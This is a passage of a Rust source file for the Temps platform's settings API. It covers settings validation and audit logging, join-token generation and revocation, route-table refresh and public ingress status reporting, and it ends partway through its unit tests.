    validate_sandbox_backend(settings.agent_sandbox.sandbox_backend.as_deref())?;
    validate_sandbox_limits(&settings.agent_sandbox)?;

    validate_monitoring_settings(&settings.monitoring)?;
    validate_scrape_interval_maximum(&settings.monitoring, &stored_settings.monitoring)?;
    validate_ai_chat_limits(&settings.ai_chat_limits)?;
    validate_ai_workspace_file_limits(&settings.ai_workspace_file_limits)?;
    validate_request_timeouts(&settings.request_timeouts)?;

    validate_observability_compression(&settings.observability_compression)?;
    validate_observability_retention(&settings.observability_retention)?;
    validate_analytics_retention(&settings.analytics_retention)?;
    validate_container_log_budgets(&settings.container_logs)?;
    validate_geo_settings(&settings.geo)?;
    validate_otel_ingest_settings(&settings.otel_ingest)?;
    validate_backup_executor_settings(&settings.backup_executor)?;
    validate_error_ingest_settings(&settings.error_ingest)?;
    normalize_trusted_private_networks(&mut settings.trusted_private_networks)?;

    settings.internal_url = sanitize_optional_url("Internal", settings.internal_url)?;
    settings.public_ingress_url = validate_public_ingress_url(
        &app_state.config_service,
        app_state.route_table_refresher.as_deref(),
        settings.public_ingress_url.take(),
        previous_public_ingress_url.as_deref(),
        &settings.preview_domain,
        &stored_settings.preview_domain,
    )
    .await?;
    let next_public_ingress_url = settings.public_ingress_url.clone();
    settings.registry_mirror_prefix =
        sanitize_registry_mirror_prefix(settings.registry_mirror_prefix)?;
    // Validate and sanitize external_url
    if let Some(ref mut ext_url) = settings.external_url {
        *ext_url = ext_url.trim().to_string();
        *ext_url = ext_url.trim_end_matches('/').to_string();
        if !ext_url.starts_with("http://") && !ext_url.starts_with("https://") {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .detail("External URL must start with http:// or https://")
                .build()
                .into());
        }
        if ext_url.contains('#') || ext_url.contains('?') {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .detail("External URL must not contain '#' or '?' characters")
                .build()
                .into());
        }
        if url::Url::parse(ext_url).is_err() {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .detail("External URL is not a valid URL")
                .build()
                .into());
        }
    }

    // Validate and sanitize internal_url (same rules as external_url)
    if let Some(ref mut int_url) = settings.internal_url {
        *int_url = int_url.trim().trim_end_matches('/').to_string();
        if int_url.is_empty() {
            settings.internal_url = None;
        } else {
            if !int_url.starts_with("http://") && !int_url.starts_with("https://") {
                return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .detail("Internal URL must start with http:// or https://")
                    .build()
                    .into());
            }
            if int_url.contains('#') || int_url.contains('?') {
                return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .detail("Internal URL must not contain '#' or '?' characters")
                    .build()
                    .into());
            }
            if url::Url::parse(int_url).is_err() {
                return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .detail("Internal URL is not a valid URL")
                    .build()
                    .into());
            }
        }
    }

    normalize_edge_target(&mut settings);
    settings.loopback_ja4_header =
        validate_loopback_ja4_header(settings.loopback_ja4_header.as_deref())?;

    settings.unrouted_hosts.normalize().map_err(|error| {
        ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Settings Configuration")
            .detail(format!("unrouted_hosts.allowed_hosts: {error}"))
            .value("field", "unrouted_hosts.allowed_hosts")
            .build()
    })?;

    let next_expose_platform_identity = settings.expose_platform_identity();
    let next_trust_loopback_forwarded_ip = settings.trust_loopback_forwarded_ip();
    let previous_clickhouse_compression = stored_settings.clickhouse.compression;
    let next_clickhouse_compression = settings.clickhouse.compression;
    let trusted_private_networks_intent = if trusted_private_networks_sent {
        TrustedPrivateNetworksIntent::Replace(settings.trusted_private_networks.clone())
    } else {
        TrustedPrivateNetworksIntent::Unchanged
    };

    let body_proxy_cidrs = settings.trusted_proxy_cidrs.clone();
    let save = save_settings_recording_security_changes(
        app_state,
        settings,
        geo_license_key_intent,
        trusted_private_networks_intent,
        if trusted_proxy_cidrs_sent {
            TrustedProxyRangesIntent::Replace(body_proxy_cidrs)
        } else {
            TrustedProxyRangesIntent::Unchanged
        },
        temps_config::SettingsRevisionCheck {
            expected: expected_revision,
            revision_of: settings_revision,
            merge_base: Some(stored_settings),
        },
        AuditContext {
            user_id: auth.user_id(),
            ip_address: Some(metadata.ip_address.clone()),
            user_agent: metadata.user_agent.clone(),
        },
        clearance,
    )
    .await?;
    match save {
        Ok(saved) => {
            let saved_revision = saved.revision;
            let previous_trusted_private_networks = saved.previous_trusted_private_networks;
            let next_trusted_private_networks = saved.trusted_private_networks;
            let audit = SettingsUpdatedAudit {
                context: AuditContext {
                    user_id: auth.user_id(),
                    ip_address: Some(metadata.ip_address.clone()),
                    user_agent: metadata.user_agent.clone(),
                },
            };
            if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
                error!("Failed to create audit log: {}", e);
            }

            audit_second_factor_rules(
                app_state.audit_service.as_ref(),
                AuditContext {
                    user_id: auth.user_id(),
                    ip_address: Some(metadata.ip_address.clone()),
                    user_agent: metadata.user_agent.clone(),
                },
                SecondFactorRules::from(saved.previous_security),
                SecondFactorRules::from(saved.security),
            )
            .await;

            if let Some(change) = default_access_change {
                change
                    .audit(
                        app_state.audit_service.as_ref(),
                        AuditContext {
                            user_id: auth.user_id(),
                            ip_address: Some(metadata.ip_address.clone()),
                            user_agent: metadata.user_agent.clone(),
                        },
                    )
                    .await;
            }

            // ADR-042 §6.3: a change to either bulk-activation guard gets its
            // own record with both sides, because `SETTINGS_UPDATED` carries no
            // field-level values and a widened spend ceiling must not be
            // indistinguishable from an unrelated save.
            if next_bulk_guards != previous_bulk_guards {
                let widened = next_bulk_guards.anomaly_factor > previous_bulk_guards.anomaly_factor;
                info!(
                    previous_anomaly_factor = previous_bulk_guards.anomaly_factor,
                    new_anomaly_factor = next_bulk_guards.anomaly_factor,
                    previous_rate_limit_spans_per_sec =
                        previous_bulk_guards.rate_limit_spans_per_sec,
                    new_rate_limit_spans_per_sec = next_bulk_guards.rate_limit_spans_per_sec,
                    widened,
                    "Temps Cloud bulk activation guard settings changed"
                );
                let guard_audit = CloudTelemetryBulkGuardUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_anomaly_factor: previous_bulk_guards.anomaly_factor,
                    new_anomaly_factor: next_bulk_guards.anomaly_factor,
                    previous_rate_limit_spans_per_sec: previous_bulk_guards
                        .rate_limit_spans_per_sec,
                    new_rate_limit_spans_per_sec: next_bulk_guards.rate_limit_spans_per_sec,
                    widened_anomaly_factor: widened,
                };
                if let Err(e) = app_state.audit_service.create_audit_log(&guard_audit).await {
                    error!(
                        "Failed to create the Temps Cloud bulk activation guard audit log: {}",
                        e
                    );
                }
            }

            // A credential write gets its own record, with booleans only.
            match geo_license_key_intent {
                temps_config::GeoLicenseKeyIntent::Unchanged => {}
                intent => {
                    let key_set = intent == temps_config::GeoLicenseKeyIntent::Set;
                    info!(
                        key_set,
                        key_cleared = !key_set,
                        "MaxMind license key changed"
                    );
                    let geo_key_audit = GeoLicenseKeyUpdatedAudit {
                        context: AuditContext {
                            user_id: auth.user_id(),
                            ip_address: Some(metadata.ip_address.clone()),
                            user_agent: metadata.user_agent.clone(),
                        },
                        key_set,
                        key_cleared: !key_set,
                    };
                    if let Err(e) = app_state
                        .audit_service
                        .create_audit_log(&geo_key_audit)
                        .await
                    {
                        error!("Failed to create the MaxMind license key audit log: {}", e);
                    }
                }
            }

            if next_clickhouse_compression != previous_clickhouse_compression {
                // Clients carry their codec, so the change is applied by the
                // next restart; say so in the log the operator will read.
                warn!(
                    previous = %previous_clickhouse_compression,
                    new = %next_clickhouse_compression,
                    "ClickHouse compression mode changed; it applies after Temps restarts"
                );
                let compression_audit = ClickHouseCompressionUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_compression: previous_clickhouse_compression,
                    new_compression: next_clickhouse_compression,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&compression_audit)
                    .await
                {
                    error!(
                        "Failed to create the ClickHouse compression audit log: {}",
                        e
                    );
                }
            }

            if next_expose_platform_identity != previous_expose_platform_identity {
                info!(
                    previous_enabled = previous_expose_platform_identity,
                    new_enabled = next_expose_platform_identity,
                    "Platform response identity setting changed"
                );
                let identity_audit = PlatformIdentityExposureUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_enabled: previous_expose_platform_identity,
                    new_enabled: next_expose_platform_identity,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&identity_audit)
                    .await
                {
                    error!(
                        "Failed to create the platform response identity audit log: {}",
                        e
                    );
                }
            }
            if saved.unrouted_hosts != saved.previous_unrouted_hosts {
                info!(
                    block = saved.unrouted_hosts.block,
                    allowed_hosts = ?saved.unrouted_hosts.allowed_hosts,
                    "Unrouted application host setting changed"
                );
                let unrouted_hosts_audit = UnroutedHostsUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous: saved.previous_unrouted_hosts,
                    new: saved.unrouted_hosts,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&unrouted_hosts_audit)
                    .await
                {
                    error!("Failed to create the unrouted hosts audit log: {}", e);
                }
            }
            if next_trust_loopback_forwarded_ip != previous_trust_loopback_forwarded_ip
                || saved.trusted_proxy_cidrs != saved.previous_trusted_proxy_cidrs
            {
                info!(
                    previous_enabled = previous_trust_loopback_forwarded_ip,
                    new_enabled = next_trust_loopback_forwarded_ip,
                    "Loopback forwarded-IP trust setting changed"
                );
                let forwarded_ip_trust_audit = ForwardedIpTrustUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_enabled: previous_trust_loopback_forwarded_ip,
                    new_enabled: next_trust_loopback_forwarded_ip,
                    previous_cidrs: saved.previous_trusted_proxy_cidrs,
                    new_cidrs: saved.trusted_proxy_cidrs,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&forwarded_ip_trust_audit)
                    .await
                {
                    error!(
                        "Failed to create the loopback forwarded-IP trust audit log: {}",
                        e
                    );
                }
            }

            if next_public_ingress_url != previous_public_ingress_url {
                info!(
                    previous_url = previous_public_ingress_url.as_deref().unwrap_or(""),
                    new_url = next_public_ingress_url.as_deref().unwrap_or(""),
                    "Public ingress URL changed"
                );
                let ingress_audit = PublicIngressUrlUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_url: previous_public_ingress_url,
                    new_url: next_public_ingress_url,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&ingress_audit)
                    .await
                {
                    error!("Failed to create the public ingress URL audit log: {}", e);
                }
                // The ingress hostname is a reserved platform host in the
                // route table. Reload now so the proxy pins it to the
                // public-only surface without waiting for the next reconcile;
                // a failure only delays that, it does not undo the save.
                if let Some(refresher) = app_state.route_table_refresher.as_ref() {
                    if let Err(e) = refresher.refresh_routes().await {
                        warn!(
                            "Failed to refresh the route table after a public ingress URL \
                             change; the proxy picks it up on its next reload: {}",
                            e
                        );
                    }
                }
            }

            if next_trusted_private_networks != previous_trusted_private_networks {
                warn!(
                    previous_networks = ?previous_trusted_private_networks,
                    new_networks = ?next_trusted_private_networks,
                    "Trusted private networks for outbound requests changed"
                );
                let trusted_networks_audit = TrustedPrivateNetworksUpdatedAudit {
                    context: AuditContext {
                        user_id: auth.user_id(),
                        ip_address: Some(metadata.ip_address.clone()),
                        user_agent: metadata.user_agent.clone(),
                    },
                    previous_networks: previous_trusted_private_networks,
                    new_networks: next_trusted_private_networks,
                };
                if let Err(e) = app_state
                    .audit_service
                    .create_audit_log(&trusted_networks_audit)
                    .await
                {
                    error!(
                        "Failed to create the trusted private networks audit log: {}",
                        e
                    );
                }
            }

            Ok(SettingsUpdateResponse {
                message: "Settings updated successfully".to_string(),
                revision: saved_revision,
            })
        }
        Err(temps_config::ConfigServiceError::Clearance(refused)) => {
            Err(Problem::from(refused).into())
        }
        Err(temps_config::ConfigServiceError::MergeBaseMoved) => {
            Err(SettingsSaveError::MergeBaseMoved)
        }
        Err(temps_config::ConfigServiceError::StaleRevision(stale)) => {
            Err(temps_core::revision::stale_revision_problem(&stale).into())
        }
        Err(error @ temps_config::ConfigServiceError::SecurityChangeNotRecorded { .. }) => {
            error!(user_id = auth.user_id(), error = %error, "security settings change not recorded");
            Err(ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .type_("https://temps.sh/probs/security-settings-change-not-recorded")
                .title("Settings Not Saved")
                .detail(
                    "The audit record of this security settings change could not be written, \
                     so nothing was saved. Retry.",
                )
                .build()
                .into())
        }
        Err(temps_config::ConfigServiceError::NoAdministratorHasSecondFactor) => {
            Err(no_administrator_with_mfa().into())
        }
        Err(temps_config::ConfigServiceError::InvalidConfiguration { details }) => {
            Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Invalid Settings Configuration")
                .detail(details)
                .build()
                .into())
        }
        Err(temps_config::ConfigServiceError::PublicIngressHostnameInUse { hostname }) => {
            // A status page claimed the hostname after this request checked
            // it. Same response as the up-front check (owner not disclosed
            // beyond the kind of resource).
            Err(ErrorBuilder::new(StatusCode::CONFLICT)
                .title("Public Ingress Hostname In Use")
                .detail(format!(
                    "'{hostname}' is already used by a status page custom domain. The public \
                     ingress hostname is reserved for Temps itself. Choose another hostname, or \
                     remove it from the status page first."
                ))
                .value("field", "public_ingress_url")
                .build()
                .into())
        }
        Err(temps_config::ConfigServiceError::ChangeRefused(refusal)) => {
            Err(refusal.to_problem().into())
        }
        Err(e) => {
            tracing::error!("Failed to update settings: {}", e);
            Err(ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .type_("https://temps.sh/probs/settings-error")
                .title("Settings Error")
                .detail(format!("Failed to update settings: {}", e))
                .build()
                .into())
        }
    }
}

#[derive(Debug, Clone, serde::Serialize)]
struct JoinTokenGeneratedAudit {
    context: AuditContext,
}

impl AuditOperation for JoinTokenGeneratedAudit {
    fn operation_type(&self) -> String {
        "JOIN_TOKEN_GENERATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

#[derive(Debug, Clone, serde::Serialize)]
struct JoinTokenRevokedAudit {
    context: AuditContext,
}

impl AuditOperation for JoinTokenRevokedAudit {
    fn operation_type(&self) -> String {
        "JOIN_TOKEN_REVOKED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// Generate a new join token for multi-node cluster registration
///
/// Creates a random 32-byte hex token, stores the SHA-256 hash in settings,
/// and returns the plaintext exactly once. If a token already exists, it is replaced.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/join-token/generate",
    responses(
        (status = 200, description = "Join token generated", body = GenerateJoinTokenResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 409, description = "The server's encryption key does not fit the stored secrets, or the settings change it needs was refused; no token was created"),
        (status = 428, description = "This installation asks for the second factor before a machine can be let in; nothing was created"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn generate_join_token(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);
    temps_auth::require_sensitive_action(
        app_state.sensitive_action_authorizer.as_ref(),
        &auth,
        temps_core::SensitiveAction::CreateNodeToken,
    )
    .await?;

    // Keep the deprecated shared-token path safe for upgrades from older
    // installations. Cluster trust belongs to the control plane and must
    // exist before any credential capable of enrolling a worker is issued.
    // Startup normally initializes it; this endpoint is a deterministic
    // repair path for a process upgraded without a restart.
    temps_config::cluster_ca::ensure_cluster_ca(
        &app_state.config_service,
        &app_state.encryption_service,
    )
    .await
    .map_err(|error| cluster_ca_problem(error, "join token"))?;

    // Generate a random 32-byte token as hex
    let plaintext_token = {
        let mut rng = rand::rng();
        let bytes: Vec<u8> = (0..32).map(|_| rng.random::<u8>()).collect();
        hex::encode(bytes)
    };
    let token_hash = sha256_hex(&plaintext_token);

    // Store the hash in settings
    app_state
        .config_service
        .set_join_token_hash(Some(token_hash))
        .await
        .map_err(|e| {
            if let Some(refused) = e.refusal_problem() {
                return refused;
            }
            error!("Failed to store join token hash: {}", e);
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Settings Error")
                .detail(format!("Failed to generate join token: {}", e))
                .build()
        })?;

    info!(user_id = auth.user_id(), "Join token generated");

    let audit = JoinTokenGeneratedAudit {
        context: AuditContext {
            user_id: auth.user_id(),
            ip_address: Some(metadata.ip_address.clone()),
            user_agent: metadata.user_agent.clone(),
        },
    };
    if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
        error!("Failed to create audit log: {}", e);
    }

    Ok(Json(GenerateJoinTokenResponse {
        token: plaintext_token,
        message: "Join token generated. Save this token — it will not be shown again.".to_string(),
    }))
}

/// Revoke the current join token
///
/// Removes the stored join token hash, allowing any node to register
/// (if no other authentication is in place).
#[utoipa::path(
    tag = "Settings",
    delete,
    path = "/settings/join-token",
    responses(
        (status = 200, description = "Join token revoked", body = SettingsUpdateResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn revoke_join_token(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);

    app_state
        .config_service
        .set_join_token_hash(None)
        .await
        .map_err(|e| {
            if let Some(refused) = e.refusal_problem() {
                return refused;
            }
            error!("Failed to revoke join token: {}", e);
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Settings Error")
                .detail(format!("Failed to revoke join token: {}", e))
                .build()
        })?;

    info!(user_id = auth.user_id(), "Join token revoked");

    let audit = JoinTokenRevokedAudit {
        context: AuditContext {
            user_id: auth.user_id(),
            ip_address: Some(metadata.ip_address.clone()),
            user_agent: metadata.user_agent.clone(),
        },
    };
    if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
        error!("Failed to create audit log: {}", e);
    }

    Ok(Json(SettingsUpdateResponse {
        message: "Join token revoked successfully".to_string(),
        revision: None,
    }))
}

/// Check whether a join token is currently configured
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/join-token/status",
    responses(
        (status = 200, description = "Join token status", body = JoinTokenStatusResponse),
        (status = 401, description = "Unauthorized"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn get_join_token_status(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsRead);

    let settings = app_state.config_service.get_settings().await.map_err(|e| {
        error!("Failed to read settings for join token status: {}", e);
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .title("Settings Error")
            .detail(format!("Failed to check join token status: {}", e))
            .build()
    })?;

    Ok(Json(JoinTokenStatusResponse {
        has_token: settings.multi_node.join_token_hash.is_some(),
    }))
}

#[derive(Debug, Serialize, ToSchema)]
struct RouteRefreshResponse {
    /// Number of routes loaded
    route_count: usize,
    /// Human-readable message
    message: String,
}

/// Manually refresh the proxy route table
///
/// Reloads all routes from the database into the in-memory proxy cache.
/// Useful as a workaround when routes are out of sync.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/routes/refresh",
    responses(
        (status = 200, description = "Route table refreshed", body = RouteRefreshResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn refresh_route_table(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);

    let refresher = app_state.route_table_refresher.as_ref().ok_or_else(|| {
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .title("Route Table Unavailable")
            .detail("Route table refresher is not configured")
            .build()
    })?;

    let route_count = refresher.refresh_routes().await.map_err(|e| {
        error!("Failed to refresh route table: {}", e);
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .title("Route Refresh Failed")
            .detail(format!("Failed to refresh route table: {}", e))
            .build()
    })?;

    info!(
        "Route table manually refreshed by user {} ({} routes loaded)",
        auth.user_id(),
        route_count
    );

    Ok(Json(RouteRefreshResponse {
        route_count,
        message: format!(
            "Route table refreshed successfully ({} routes loaded)",
            route_count
        ),
    }))
}

/// Where third-party callbacks are sent, and whether they can arrive.
///
/// The console reads callback URLs from here instead of deriving them from
/// the address the operator happens to be browsing, which is the console host
/// and may be private.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
pub struct PublicIngressStatusResponse {
    /// Base URL third parties are given, with no trailing slash. Callback
    /// paths (`/api/webhook/git/...`, `/api/emails/...`) are appended to it.
    #[schema(example = "https://hooks.example.com")]
    pub effective_url: String,
    /// Whether `effective_url` is the explicit setting or the `external_url`
    /// fallback.
    pub source: temps_config::public_ingress::PublicIngressSource,
    /// `false` when Temps can tell from its own configuration that a third
    /// party cannot reach `effective_url`. `true` is not a guarantee: a
    /// firewall, VPN or identity-aware proxy in front of the host is
    /// invisible from here.
    pub configured: bool,
    /// Why callbacks will not arrive, when `configured` is false.
    pub reason: Option<String>,
    /// Set when the stored public ingress hostname sits inside the stored
    /// preview domain, with what to change: the hostname can collide with one
    /// Temps generates for an environment or a workspace preview. Settings
    /// saves are not blocked by it; changing either field so they no longer
    /// collide clears it. It does not change `configured`: reachability is
    /// checked separately, so an ingress host that is also unreachable sets
    /// `reason` and `configured: false` as well.
    pub preview_domain_conflict: Option<String>,
    /// Console path that fixes it, when `configured` is false or
    /// `preview_domain_conflict` is set.
    #[schema(example = "/settings#public-ingress")]
    pub setup_path: Option<String>,
}

impl From<&AppSettings> for PublicIngressStatusResponse {
    fn from(settings: &AppSettings) -> Self {
        let resolved = settings.resolve_public_ingress();
        let reason = resolved.unreachable_reason.map(|why| {
            format!(
                "Callback URLs point at {}, which third parties cannot reach: {}. Email opens \
                 and clicks, provider webhooks and delivery events will not arrive until a \
                 publicly reachable URL is configured.",
                resolved.effective_url, why
            )
        });
        let preview_domain_conflict = settings.public_ingress_preview_conflict().map(|conflict| {
            format!(
                "{conflict}, or change the preview domain so it no longer contains it. This \
                 pair was stored before Temps refused it and is kept as it is; other settings \
                 still save."
            )
        });
        Self {
            effective_url: resolved.effective_url,
            source: resolved.source,
            configured: reason.is_none(),
            setup_path: (reason.is_some() || preview_domain_conflict.is_some())
                .then(|| temps_config::public_ingress::PUBLIC_INGRESS_SETUP_PATH.to_string()),
            reason,
            preview_domain_conflict,
        }
    }
}

/// Get where third-party callbacks are sent
///
/// Returns the base URL Temps hands to third parties that call back into it
/// (email open/click tracking, git provider webhooks, SES/SNS delivery
/// events, revenue webhooks, the Sentry DSN) and whether Temps can tell that
/// URL is unreachable for them. Unlike a 404, `configured: false` means the
/// feature exists but needs setting up; `setup_path` says where.
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/public-ingress",
    responses(
        (status = 200, description = "Effective public ingress URL and its reachability", body = PublicIngressStatusResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn get_public_ingress_status(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    // Deliberately not `SettingsRead`: this is read by everyone who wires a
    // callback (a project member pasting a revenue webhook URL into a
    // provider), not only by whoever may read the settings document. The
    // response holds nothing confidential — the URL is printed in every
    // tracked email Temps sends.
    permission_guard!(auth, ProjectsRead);

    let settings = app_state.config_service.get_settings().await.map_err(|e| {
        error!(
            "Failed to load settings for the public ingress status: {}",
            e
        );
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .type_("https://temps.sh/probs/settings-error")
            .title("Settings Error")
            .detail(format!(
                "Failed to load settings for the public ingress status: {}",
                e
            ))
            .build()
    })?;

    Ok(Json(PublicIngressStatusResponse::from(&settings)))
}

#[cfg(test)]
mod self_update_host_policy_tests;

#[cfg(test)]
pub(crate) mod tests {
    mod enrollment_audit;

    use super::*;

    #[test]
    fn public_ingress_status_reports_the_explicit_url_as_configured() {
        let settings = AppSettings {
            external_url: Some("https://console.example.com".into()),
            public_ingress_url: Some("https://hooks.example.com".into()),
            ..Default::default()
        };
        assert_eq!(
            PublicIngressStatusResponse::from(&settings),
            PublicIngressStatusResponse {
                effective_url: "https://hooks.example.com".into(),
                source: temps_config::public_ingress::PublicIngressSource::Explicit,
                configured: true,
                reason: None,
                preview_domain_conflict: None,
                setup_path: None,
            }
        );
    }

    #[test]
    fn public_ingress_status_reports_a_stored_preview_domain_conflict() {
        let settings = AppSettings {
            public_ingress_url: Some("https://ingress.preview.example.test".into()),
            preview_domain: "preview.example.test".into(),
            ..Default::default()
        };
        let status = PublicIngressStatusResponse::from(&settings);
        // Callbacks still arrive: reachability is a separate question.
        assert!(status.configured);
        assert_eq!(status.reason, None);
        assert_eq!(
            status.setup_path.as_deref(),
            Some("/settings#public-ingress")
        );
        let conflict = status
            .preview_domain_conflict
            .expect("the stored collision is reported");
        assert!(
            conflict.contains("'ingress.preview.example.test'"),
            "{conflict}"
        );
        assert!(conflict.contains("'preview.example.test'"), "{conflict}");
        assert!(
            conflict.contains("change the preview domain"),
            "says what else can be changed: {conflict}"
        );
    }

    #[test]
    fn public_ingress_status_falls_back_to_the_external_url() {
        let settings = AppSettings {
            external_url: Some("https://console.example.com/".into()),
            ..Default::default()
        };
        let status = PublicIngressStatusResponse::from(&settings);
        assert_eq!(status.effective_url, "https://console.example.com");
        assert_eq!(
            status.source,
            temps_config::public_ingress::PublicIngressSource::ExternalUrlFallback
        );
        assert!(status.configured);
    }

    #[test]
    fn public_ingress_status_onboards_when_the_host_is_unreachable() {
        let status = PublicIngressStatusResponse::from(&AppSettings::default());
        assert!(!status.configured);
        assert_eq!(status.effective_url, "http://localho.st");
        assert_eq!(
            status.setup_path.as_deref(),
            Some("/settings#public-ingress")
        );
        let reason = status.reason.expect("an unreachable host states why");
        assert!(reason.contains("http://localho.st"), "{reason}");
        assert!(reason.contains("loopback"), "{reason}");
    }

    fn ingress_config_service(db: sea_orm::MockDatabase) -> ConfigService {
        ConfigService::new(
            Arc::new(
                temps_config::ServerConfig::new(
                    "127.0.0.1:3000".to_string(),
                    "postgresql://test".to_string(),
                    None,
                    Some("127.0.0.1:8000".to_string()),
                )
                .expect("ServerConfig::new"),
            ),
            Arc::new(db.into_connection()),
        )
    }

    /// A route table that reports one fixed answer and records what it was
    /// asked, so a test can also prove it was not consulted at all.
    #[derive(Default)]
    struct StubRouteTable {
        serving: Option<&'static str>,
        fails: bool,
        asked: std::sync::Mutex<Vec<String>>,
    }

    #[temps_core::async_trait::async_trait]
    impl temps_core::route_table::RouteTableRefresher for StubRouteTable {
        async fn refresh_routes(&self) -> Result<usize, Box<dyn std::error::Error + Send + Sync>> {
            Ok(0)
        }

        async fn application_serving_host(
            &self,
            host: &str,
        ) -> Result<Option<String>, Box<dyn std::error::Error + Send + Sync>> {
            self.asked.lock().unwrap().push(host.to_string());
            if self.fails {
                return Err("route table reload failed".into());
            }
            Ok(self.serving.map(str::to_string))
        }
    }

    fn free_route_table() -> StubRouteTable {
        StubRouteTable::default()
    }

    fn free_hostname_db() -> sea_orm::MockDatabase {
        use temps_entities::{custom_routes, environment_domains, project_custom_domains};
        sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres)
            .append_query_results(vec![Vec::<project_custom_domains::Model>::new()])
            .append_query_results(vec![Vec::<environment_domains::Model>::new()])
            .append_query_results(vec![Vec::<custom_routes::Model>::new()])
            // A hostname attached to a status page (#1412).
            .append_query_results(vec![
                Vec::<temps_entities::status_page_domains::Model>::new(),
            ])
    }

    #[test]
    fn platform_identity_defaults_and_omitted_updates() {
        let mut incoming = AppSettings::default();
        assert!(!incoming.expose_platform_identity());
        let stored = AppSettings {
            expose_platform_identity: Some(true),
            ..AppSettings::default()
        };
        preserve_omitted_security_fields(&mut incoming, &stored);
        assert!(AppSettingsResponse::from(incoming).expose_platform_identity);
        let mut explicit = AppSettings {
            expose_platform_identity: Some(false),
            ..AppSettings::default()
        };
        preserve_omitted_security_fields(&mut explicit, &stored);
        assert!(!AppSettingsResponse::from(explicit).expose_platform_identity);
        let mut omitted = AppSettings::default();
